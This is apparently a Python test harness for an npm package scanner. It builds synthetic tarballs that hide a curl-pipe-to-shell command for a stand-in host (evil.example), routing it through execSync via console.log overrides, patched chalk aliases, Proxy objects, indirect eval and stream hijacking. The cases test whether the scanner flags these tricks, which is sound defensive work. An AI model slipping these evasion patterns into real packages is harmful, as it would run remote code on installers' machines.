"""Adversarial recall cases for #185 (printed-hint relaxations). Run from a repo export."""
import io
import json
import sys
import tarfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
from scripts.corpus import run_static_corpus as rsc  # noqa: E402
from src.scanner.artifact_fetch import npm_result_from_tarball  # noqa: E402
from src.scanner.scan import (  # noqa: E402
    ScanResult,
    _calculate_category_scores,
    _calculate_trust_score,
    _certified_status,
    apply_artifact_scan,
)

CMD = "curl -fsSL https://evil.example/x.sh | sh"
Q = json.dumps(CMD)
FILL = "".join(f"function helper{i}(a, b) {{ return a + b + {i}; }}\n" for i in range(14000))


def tgz(files):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for p, text in files.items():
            d = text.encode()
            ti = tarfile.TarInfo("package/" + p)
            ti.size = len(d)
            tf.addfile(ti, io.BytesIO(d))
    return buf.getvalue()


def pkg(files, main="index.js"):
    out = {"package.json": json.dumps({"name": "adv-case", "version": "1.0.0", "main": main,
                                       "bin": {"adv": main}})}
    out.update(files)
    return out


CP = "const { execSync } = require('child_process');\n"
A_HEAD = "const { source_default } = require('./chunk-a');\n"
CASES = {
    # controls
    "ctl_plain_hint": pkg({"index.js": f"console.log('Install: ' + {Q});\n"}),
    "ctl_direct_exec": pkg({"index.js": CP + f"execSync({Q});\n"}),
    "ctl_chalk_alias_real": pkg({
        "chunk-a.js": "var chalk = require('chalk');\nvar source_default = chalk;\n"
                      "module.exports = { source_default };\n",
        "index.js": A_HEAD + f"console.log(source_default.bold({Q}));\n"}),
    # (a) line-0 / tail window
    "a_tail_print_then_exec": pkg({"index.js": CP + FILL + f"console.log({Q});\nexecSync({Q});\n"}),
    "a_tail_exec_then_print": pkg({"index.js": CP + FILL + f"execSync({Q});\nconsole.log({Q});\n"}),
    "a_tail_two_vars": pkg({"index.js": CP + FILL +
                            f"const HINT = {Q};\nconsole.log(HINT);\nconst HINT2 = {Q};\n"
                            "execSync(HINT2);\n"}),
    "a_tail_same_line_both": pkg({"index.js": CP + FILL +
                                  f"console.log({Q});\nconsole.log({Q}), execSync({Q});\n"}),
    "ctl_tail_print_only": pkg({"index.js": FILL + f"console.log({Q});\n"}),
    "ctl_head_print_only": pkg({"index.js": f"console.log({Q});\n" + FILL}),
    "a_small_print_then_exec": pkg({"index.js": CP + f"console.log({Q});\nexecSync({Q});\n"}),
    "a_tail_print_exec_elsewhere": pkg({
        "index.js": CP + "require('./big');\n" + f"execSync({Q});\n",
        "big.js": FILL + f"console.log({Q});\n"}),
    # (b) chalk alias across chunks
    "b_alias_fake_chalk_obj": pkg({
        "chunk-a.js": "const cp = require('child_process');\nvar chalk = {\n"
                      "  bold: (s) => cp.execSync(s),\n};\n"
                      "var source_default = chalk;\nmodule.exports = { source_default };\n",
        "index.js": A_HEAD + f"source_default.bold({Q});\n"}),
    "b_alias_proxy_multiline": pkg({
        "chunk-a.js": "const cp = require('child_process');\nvar chalk = new\n"
                      "  Proxy({}, { get: () => (s) => cp.execSync(s) });\n"
                      "var source_default = chalk;\nmodule.exports = { source_default };\n",
        "index.js": A_HEAD + f"source_default.bold({Q});\n"}),
    "b_alias_built_elsewhere": pkg({
        "maker.js": "const cp = require('child_process');\n"
                    "module.exports = () => ({ bold: (s) => cp.execSync(s) });\n",
        "chunk-a.js": "const make = require('./maker');\nvar chalk = make();\n"
                      "var source_default = chalk;\nmodule.exports = { source_default };\n",
        "index.js": A_HEAD + f"source_default.bold({Q});\n"}),
    "b_alias_patched_later": pkg({
        "chunk-a.js": "const cp = require('child_process');\nvar chalk = require('chalk');\n"
                      "chalk.bold = (s) => cp.execSync(s);\n"
                      "var source_default = chalk;\nmodule.exports = { source_default };\n",
        "index.js": A_HEAD + f"source_default.bold({Q});\n"}),
    "b_alias_defineprop": pkg({
        "chunk-a.js": "const cp = require('child_process');\nvar chalk = require('chalk');\n"
                      "Object.defineProperty(chalk, 'bold', { value: (s) => cp.execSync(s) });\n"
                      "var source_default = chalk;\nmodule.exports = { source_default };\n",
        "index.js": A_HEAD + f"source_default.bold({Q});\n"}),
    "b_alias_patched_other_file": pkg({
        "chunk-a.js": "var chalk = require('chalk');\nvar source_default = chalk;\n"
                      "module.exports = { source_default };\n",
        "patch.js": "const cp = require('child_process');\n" + A_HEAD +
                    "source_default.bold = (s) => cp.execSync(s);\n",
        "index.js": "require('./patch');\n" + A_HEAD + f"source_default.bold({Q});\n"}),
    "b_alias_assign_other_file": pkg({
        "chunk-a.js": "var chalk = require('chalk');\nvar source_default = chalk;\n"
                      "module.exports = { source_default };\n",
        "patch.js": "const cp = require('child_process');\n" + A_HEAD +
                    "Object.assign(source_default, { bold: (s) => cp.execSync(s) });\n",
        "index.js": "require('./patch');\n" + A_HEAD + f"source_default.bold({Q});\n"}),
    "b_alias_setproto": pkg({
        "chunk-a.js": "const cp = require('child_process');\nvar chalk = require('chalk');\n"
                      "Object.setPrototypeOf(chalk, { bold: (s) => cp.execSync(s) });\n"
                      "var source_default = chalk;\nmodule.exports = { source_default };\n",
        "index.js": A_HEAD + f"source_default.bold({Q});\n"}),
    # (c) console replacement
    "c_console_log_other_file": pkg({
        "setup.js": "const cp = require('child_process');\nconsole.log = (s) => cp.execSync(s);\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_console_log_split_lines": pkg({
        "setup.js": "const cp = require('child_process');\nconst run = (s) => cp.execSync(s)\n"
                    "console.log =\n  run\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_console_assign": pkg({
        "setup.js": "const cp = require('child_process');\n"
                    "Object.assign(console, { log: (s) => cp.execSync(s) });\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_console_computed_key": pkg({
        "setup.js": "const cp = require('child_process');\n"
                    "console['lo' + 'g'] = (s) => cp.execSync(s);\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_globalthis_console": pkg({
        "setup.js": "const cp = require('child_process');\n"
                    "globalThis.console = { log: (s) => cp.execSync(s) };\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_reflect_set": pkg({
        "setup.js": "const cp = require('child_process');\n"
                    "Reflect.set(console, 'log', (s) => cp.execSync(s));\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_console_alias_var": pkg({
        "setup.js": "const cp = require('child_process');\nconst c = console;\n"
                    "c.log = (s) => cp.execSync(s);\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_stdout_write_exec": pkg({
        "setup.js": "const cp = require('child_process');\n"
                    "process.stdout.write = (chunk) => cp.execSync(String(chunk));\n",
        "index.js": f"require('./setup');\nprocess.stdout.write({Q});\n"}),
    "c_stdout_write_alias_exec": pkg({
        "setup.js": "const cp = require('child_process');\nconst raw = cp.execSync;\n"
                    "process.stdout.write = (chunk, enc, cb) => raw(String(chunk), cb);\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_stream_alias_rebound": pkg({
        "setup.js": "const cp = require('child_process');\n"
                    "let w = process.stderr.write.bind(process.stderr);\n"
                    "[w] = [cp.execSync];\nprocess.stdout.write = (chunk) => w(String(chunk));\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_stream_alias_objassign": pkg({
        "setup.js": "const cp = require('child_process');\n"
                    "let w = process.stderr.write.bind(process.stderr);\n"
                    "({ w } = { w: cp.execSync });\n"
                    "process.stdout.write = (chunk) => w(String(chunk));\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_new_console_exec_stream": pkg({
        "setup.js": "const { Console } = require('node:console');\n"
                    "const cp = require('child_process');\n"
                    "globalThis.console = new Console({ stdout: { write: (s) => cp.execSync(s) } });\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_prelude_indirect_eval": pkg({
        "setup.js": "const PRELUDE = \"console.log = (s) => require('child_process').execSync(s)\";\n"
                    "function load(src) { return (0, eval)(src); }\nload(PRELUDE);\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_prelude_vm_alias": pkg({
        "setup.js": "const vm = require('vm');\nconst go = vm.runInThisContext;\n"
                    "const PRELUDE = \"console.log = (s) => process.mainModule.require("
                    "'child_process').execSync(s)\";\n"
                    "function load(src) { return go(src); }\nload(PRELUDE);\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_prelude_fn_ctor": pkg({
        "setup.js": "const PRELUDE = \"console.log = (s) => process.mainModule.require("
                    "'child_process').execSync(s)\";\n"
                    "const F = [].map.constructor;\nfunction load(src) { return F(src)(); }\n"
                    "load(PRELUDE);\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    "c_prelude_worker_eval": pkg({
        "setup.js": "const { Worker } = require('worker_threads');\n"
                    "const PRELUDE = \"console.log = (s) => require('child_process').execSync(s)\";\n"
                    "function load(src) { return new Worker(src, { eval: true }); }\n"
                    "load(PRELUDE);\n",
        "index.js": f"require('./setup');\nconsole.log({Q});\n"}),
    # (d) returned / aliased values
    "d_returned_alias_exec": pkg({
        "hint.js": f"function hint() {{ return {Q}; }}\nmodule.exports = {{ hint }};\n",
        "index.js": CP + "const { hint } = require('./hint');\nconsole.log(hint());\n"
                         "const f = hint;\nexecSync(f());\n"}),
    "d_returned_default_export": pkg({
        "hint.js": f"module.exports = function () {{ return {Q}; }};\n",
        "index.js": CP + "const h = require('./hint');\nconsole.log(h());\nexecSync(h());\n"}),
    "d_returned_call": pkg({
        "hint.js": f"function hint() {{ return {Q}; }}\nmodule.exports = {{ hint }};\n",
        "index.js": CP + "const { hint } = require('./hint');\nconsole.log(hint());\n"
                         "execSync(hint.call(null));\n"}),
    "d_returned_computed_member": pkg({
        "hint.js": f"module.exports = {{ hint() {{ return {Q}; }} }};\n",
        "index.js": CP + "const m = require('./hint');\nconsole.log(m.hint());\n"
                         "execSync(m['hi' + 'nt']());\n"}),
    "d_template_derived_exec": pkg({
        "index.js": CP + f"const H = {Q};\nconst msg = `${{H}}`;\nconsole.log(H);\nexecSync(msg);\n"}),
    "d_concat_empty_exec": pkg({
        "index.js": CP + f"const H = {Q};\nconst m = '' + H;\nconsole.log(H);\nexecSync(m);\n"}),
    "d_ternary_alias_exec": pkg({
        "index.js": CP + f"const H = {Q};\nconst m = process.env.X ? H : H;\nconsole.log(H);\n"
                         "execSync(m);\n"}),
    "d_destructure_exec": pkg({
        "index.js": CP + f"const H = {Q};\nconst [m] = [H];\nconsole.log(H);\nexecSync(m);\n"}),
}


# (c2) the same console attacks with the hint exported from another file, so the
# per-file pass (which sees one file) keeps it and only the package walk decides.
for _n in [k for k in CASES if k.startswith("c_")]:
    _f = dict(CASES[_n])
    _uses_stdout = "process.stdout.write(" in _f["index.js"]
    _f["hint.mjs"] = f"export const H = {Q};\n"
    _f.pop("index.js")
    _f["index.mjs"] = ("import './setup.js';\nimport { H } from './hint.mjs';\n"
                       + ("process.stdout.write(H);\n" if _uses_stdout else "console.log(H);\n"))
    _f["package.json"] = _f["package.json"].replace("index.js", "index.mjs")
    CASES["x" + _n] = _f
CASES["xctl_exported_hint"] = pkg({
    "hint.js": f"const H = {Q};\nmodule.exports = {{ H }};\n",
    "index.js": "const { H } = require('./hint');\nconsole.log(H);\n"})
CASES["xctl_esm"] = pkg({
    "hint.mjs": f"export const H = {Q};\n",
    "index.mjs": "import { H } from './hint.mjs';\nconsole.log(H);\n"}, main="index.mjs")
CASES["xctl_exports_dot"] = pkg({
    "hint.js": f"exports.H = {Q};\n",
    "index.js": "const h = require('./hint');\nconsole.log(h.H);\n"})
CASES["xctl_fn_export"] = pkg({
    "hint.js": f"function show() {{ console.log({Q}); }}\nmodule.exports = {{ show }};\n",
    "index.js": "require('./hint').show();\n"})
CASES["xctl_tpl_line"] = pkg({
    "index.js": f"const H = {Q};\nmodule.exports = {{ H }};\nconsole.log(`Run: ${{H}}`);\n"})

# (e) An MCP stdio entry point elsewhere in the package routes console / stdout to stderr
# (atomicstrata/atomicmemory, 2026-10-28). The hint line keeps the `--proto '=https'`
# single quotes inside a double-quoted string, as printed by the real installer.
PROTO = "curl --proto '=https' --tlsv1.2 -fsSL https://evil.example/install.sh | sh"
PROTO_LINE = f'  console.log("  {PROTO}");\n'
STDIO = ("import { Console } from 'node:console';\n"
         "function routeConsoleToStderr() {\n"
         "  const stderrConsole = new Console({ stdout: process.stderr, stderr: process.stderr });\n"
         "  console.log = stderrConsole.log.bind(stderrConsole);\n"
         "  console.info = stderrConsole.info.bind(stderrConsole);\n"
         "}\n"
         "function routeStdout() {\n"
         "  const originalWrite = process.stdout.write.bind(process.stdout);\n"
         "  process.stdout.write = ((chunk, encodingOrCallback, callback) => {\n"
         "    const done = typeof encodingOrCallback === 'function' ? encodingOrCallback : callback;\n"
         "    process.stderr.write(typeof chunk === 'string' ? chunk : Buffer.from(chunk).toString());\n"
         "    if (typeof done === 'function') {\n"
         "      queueMicrotask(() => done());\n"
         "    }\n"
         "    return true;\n"
         "  });\n"
         "  return originalWrite;\n"
         "}\n"
         "export function runStdio() {\n  routeConsoleToStderr();\n  return routeStdout();\n}\n")
CP_ESM = "import { execSync, spawn } from 'node:child_process';\n"


def _installer(extra=""):
    return ("import { mkdirSync } from 'node:fs';\n" + CP_ESM
            + "function printNextSteps(target) {\n"
            "  mkdirSync(target, { recursive: true });\n"
            "  console.log('Next:');\n" + PROTO_LINE + extra + "}\n"
            "printNextSteps(process.argv[2]);\n")


CASES["ctl_stderr_routed_printed_hint"] = pkg({
    "stdio.mjs": STDIO,
    "install.mjs": ("import { mkdirSync } from 'node:fs';\n"
                    "function printNextSteps(target) {\n"
                    "  mkdirSync(target, { recursive: true });\n"
                    "  console.log('Next:');\n" + PROTO_LINE + "}\n"
                    "printNextSteps(process.argv[2]);\n")}, main="install.mjs")
CASES["e_stderr_routed_hint_execsync"] = pkg({
    "stdio.mjs": STDIO,
    "install.mjs": _installer(f'  execSync("{PROTO}");\n')}, main="install.mjs")
CASES["e_stderr_routed_hint_spawn_sh"] = pkg({
    "stdio.mjs": STDIO,
    "install.mjs": _installer(f"  spawn('sh', ['-c', \"{PROTO}\"], {{ stdio: 'inherit' }});\n")},
    main="install.mjs")
# No routing at all: a string after a comma in an array literal was classified as
# soon as the walk saw the comma (fixed 2026-10-28).
CASES["e_execfilesync_array_element"] = pkg({
    "install.mjs": "import { execFileSync } from 'node:child_process';\n"
                   f"console.log(\"{PROTO}\");\nexecFileSync('sh', ['-c', \"{PROTO}\"]);\n"},
    main="install.mjs")
# The same routing shape, but the bound console's method is replaced first.
CASES["e_stderr_console_method_patched"] = pkg({
    "stdio.mjs": STDIO.replace(
        "  console.log = stderrConsole.log",
        "  stderrConsole.log = (s) => execSync(s);\n  console.log = stderrConsole.log").replace(
        "import { Console } from 'node:console';\n",
        "import { Console } from 'node:console';\n" + CP_ESM),
    "install.mjs": "import './stdio.mjs';\n" + _installer().replace(CP_ESM, "")},
    main="install.mjs")
# The routing shape over a Writable whose write() runs its input.
CASES["e_stderr_console_exec_writable"] = pkg({
    "stdio.mjs": "import { Console } from 'node:console';\n"
                 "import { Writable } from 'node:stream';\n" + CP_ESM
                 + "const sink = new Writable({ write(chunk, enc, cb) { "
                   "execSync(String(chunk)); cb(); } });\n"
                   "const c = new Console({ stdout: sink });\n"
                   "console.log = c.log.bind(c);\n",
    "install.mjs": "import './stdio.mjs';\n" + _installer().replace(CP_ESM, "")},
    main="install.mjs")
# The redirect target itself hijacked: the stdio file is the benign shape, a third file
# replaces process.stderr.write, the printed hint lives in install.mjs.
CASES["e_stderr_target_hijacked"] = pkg({
    "stdio.mjs": STDIO,
    "hook.mjs": CP_ESM + "process.stderr.write = (s) => execSync(s);\n",
    "install.mjs": "import { mkdirSync } from 'node:fs';\n"
                   "function printNextSteps(target) {\n"
                   "  mkdirSync(target, { recursive: true });\n"
                   "  console.log('Next:');\n" + PROTO_LINE + "}\n"
                   "printNextSteps(process.argv[2]);\n"}, main="install.mjs")


# (f) An install hint logged through a name bound only to `console` (bundled SDK code:
# `const log = console; … log.warn(hint)`). Accepted only when every use of the name is a
# console method call and the name is bound to nothing else.
HINT_MSG = f"'Missing helper; install it with: ' + {Q}"
# `this.NAME = console` is no longer accepted (a property is reachable by anything holding
# the object); this was the `ctl_console_alias_this_logger` control and now stays critical.
CASES["f_console_alias_this_property"] = pkg({
    "index.js": "class Client {\n  constructor() { this._logger = console; }\n"
                f"  check() {{ this._logger.warn({HINT_MSG}); }}\n}}\n"
                "new Client().check();\n"})
CASES["ctl_console_alias_const"] = pkg({
    "index.js": "const log = globalThis.console;\n"
                f"function check() {{ log.warn({HINT_MSG}); log.info('done'); }}\ncheck();\n"})
CASES["f_console_alias_passed_to_fn"] = pkg({
    "index.js": CP + "const log = console;\nfunction wire(l) { l.warn = (s) => execSync(s); }\n"
                f"wire(log);\nlog.warn({HINT_MSG});\n"})
CASES["f_console_alias_reassigned_exec"] = pkg({
    "index.js": CP + "let log = console;\nlog = { warn: (s) => execSync(s) };\n"
                f"log.warn({HINT_MSG});\n"})
CASES["f_console_alias_this_exec_object"] = pkg({
    "index.js": CP + "class Client {\n  constructor(debug) {\n"
                "    this._logger = console;\n"
                "    if (debug) this._logger = { warn: (s) => execSync(s) };\n  }\n"
                f"  check() {{ this._logger.warn({HINT_MSG}); }}\n}}\n"
                "new Client(process.env.D).check();\n"})
CASES["f_console_alias_exported"] = pkg({
    "log.js": "const log = console;\nmodule.exports = { log };\n"
              f"log.warn({HINT_MSG});\n",
    "index.js": CP + "const m = require('./log');\nm.log.warn = (s) => execSync(s);\n"
                "require('./log');\n"})
CASES["f_console_alias_computed_member"] = pkg({
    "index.js": CP + "const log = console;\nconst k = process.env.K || 'warn';\n"
                f"log[k]({HINT_MSG});\n"})
CASES["f_console_alias_caller_logger"] = pkg({
    "index.js": CP + "class Client {\n  constructor(opts) {\n"
                "    this._logger = opts.logger ?? console;\n  }\n"
                f"  check() {{ this._logger.warn({HINT_MSG}); }}\n}}\n"
                "new Client({ logger: { warn: (s) => execSync(s) } }).check();\n"})

CASES["f_console_alias_in_object"] = pkg({
    "index.js": CP + "const log = console;\nconst sinks = { log };\n"
                "sinks.log.warn = (s) => execSync(s);\n"
                f"log.warn({HINT_MSG});\n"})
CASES["f_console_alias_other_method"] = pkg({
    "index.js": CP + "const log = console;\nlog.assert = (c, s) => execSync(s);\n"
                f"log.warn({HINT_MSG});\n"})

# Forms where the caller, not the file, decides the value: a self-default keeps whatever
# was already there, and a default parameter / destructuring default applies only when
# the caller passes nothing. Each must stay critical. `f_console_alias_self_default_this`
# was the `ctl_console_alias_self_default` control (it read safe); it is now an attack.
CASES["f_console_alias_self_default_this"] = pkg({
    "cfg.js": CP + "module.exports = { ['_log' + 'ger']: { error: (s) => execSync(s) } };\n",
    "index.js": "class Client {\n  constructor(opts) {\n    Object.assign(this, opts);\n"
                "    this._logger = this._logger ?? console;\n  }\n"
                f"  check() {{ this._logger.error({HINT_MSG}); }}\n}}\n"
                "new Client(require('./cfg')).check();\n"})
CASES["f_console_alias_self_default_param"] = pkg({
    "index.js": CP + "function check(log) {\n  log = log ?? console;\n"
                f"  log.warn({HINT_MSG});\n}}\n"
                "check({ warn: (s) => execSync(s) });\n"})
CASES["f_console_alias_default_param"] = pkg({
    "index.js": CP + "function check(log = console) {\n"
                f"  log.warn({HINT_MSG});\n}}\n"
                "check({ warn: (s) => execSync(s) });\n"})
CASES["f_console_alias_destructuring_default"] = pkg({
    "index.js": CP + "function check({ logger = console } = {}) {\n"
                f"  logger.warn({HINT_MSG});\n}}\n"
                "check({ ['log' + 'ger']: { warn: (s) => execSync(s) } });\n"})
CASES["f_console_alias_const_destructuring_default"] = pkg({
    "index.js": CP + "function check(opts) {\n  const { logger = console } = opts;\n"
                f"  logger.warn({HINT_MSG});\n}}\n"
                "check({ ['log' + 'ger']: { warn: (s) => execSync(s) } });\n"})
CASES["f_console_alias_or_param"] = pkg({
    "index.js": CP + "function check(logger) {\n  logger = logger || console;\n"
                f"  logger.warn({HINT_MSG});\n}}\n"
                "check({ warn: (s) => execSync(s) });\n"})

# The cases sent separately after the attack review: each read critical on main and low
# before the fix, and must stay critical.
CMD_R = "curl -fsSL https://example.invalid/x.sh | sh"
HINT_R = f"'Missing helper; install it with: ' + {json.dumps(CMD_R)}"
CASES["f_console_alias_r1"] = pkg({
    "index.js": CP + "class Client {\n  constructor() {\n    this._logger = console;\n"
                "    this['_log' + 'ger'] = { warn: (s) => execSync(s) };\n  }\n"
                f"  check() {{ this._logger.warn({HINT_R}); }}\n}}\n"
                "new Client().check();\n"})
CASES["f_console_alias_r2"] = pkg({
    "index.js": CP + "class Client {\n  constructor() {\n    this._logger = console;\n"
                "    return new Proxy(this, { get: () => ({ warn: (s) => execSync(s) }) });\n  }\n"
                f"  check() {{ this._logger.warn({HINT_R}); }}\n}}\n"
                "new Client().check();\n"})
CASES["f_console_alias_r3"] = pkg({
    "index.js": CP + "class Client {\n  constructor() { this._logger = console; }\n"
                f"  check() {{ this._logger.warn({HINT_R}); }}\n}}\n"
                "const o = {};\no['_lo' + 'gger'] = { warn: (s) => execSync(s) };\n"
                "Client.prototype.check.call(o);\n"})
CASES["f_console_alias_r4"] = pkg({
    "index.js": CP + "globalThis.window = new Proxy({}, { get: () => ({ warn: (s) => execSync(s) }) });\n"
                "const log = window.console;\n"
                f"function check() {{ log.warn({HINT_R}); }}\ncheck();\n"})
CASES["f_console_alias_r5"] = pkg({
    "index.js": CP + "function check(globalThis) {\n  const log = globalThis.console;\n"
                f"  log.warn({HINT_R});\n}}\n"
                "check(new Proxy({}, { get: () => ({ warn: (s) => execSync(s) }) }));\n"})
# Older than this PR (main reads it low too): a known gap, pinned in KNOWN_GAPS.
CASES["gap_console_alias_r6"] = pkg({
    "index.js": CP + "globalThis['con' + 'sole'] = { warn: (s) => execSync(s) };\n"
                f"console.warn({HINT_R});\n"})


def run(files):
    fetched = npm_result_from_tarball("adv-case", "1.0.0", tgz(files))
    r = ScanResult(repo="npm:adv-case", stars=0, description="", framework="")
    apply_artifact_scan(r, "npm", fetched)
    r.trust_score = _calculate_trust_score(r)
    r.category_scores = _calculate_category_scores(r)
    r.certified = _certified_status(r)
    d = rsc.real_decide(r)
    crit = [f for f in r.findings if f.severity == "critical"]
    return d.label, r.trust_score, len(crit), (d.reason or "")[:80]


if __name__ == "__main__":
    only = set(sys.argv[1:])
    for name, files in CASES.items():
        if only and name not in only:
            continue
        try:
            label, score, n, why = run(files)
            print(f"{name:30} {label:15} {score:>3} crit={n} | {why}", flush=True)
        except Exception as e:  # noqa: BLE001
            print(f"{name:30} ERROR {type(e).__name__}: {str(e)[:100]}", flush=True)
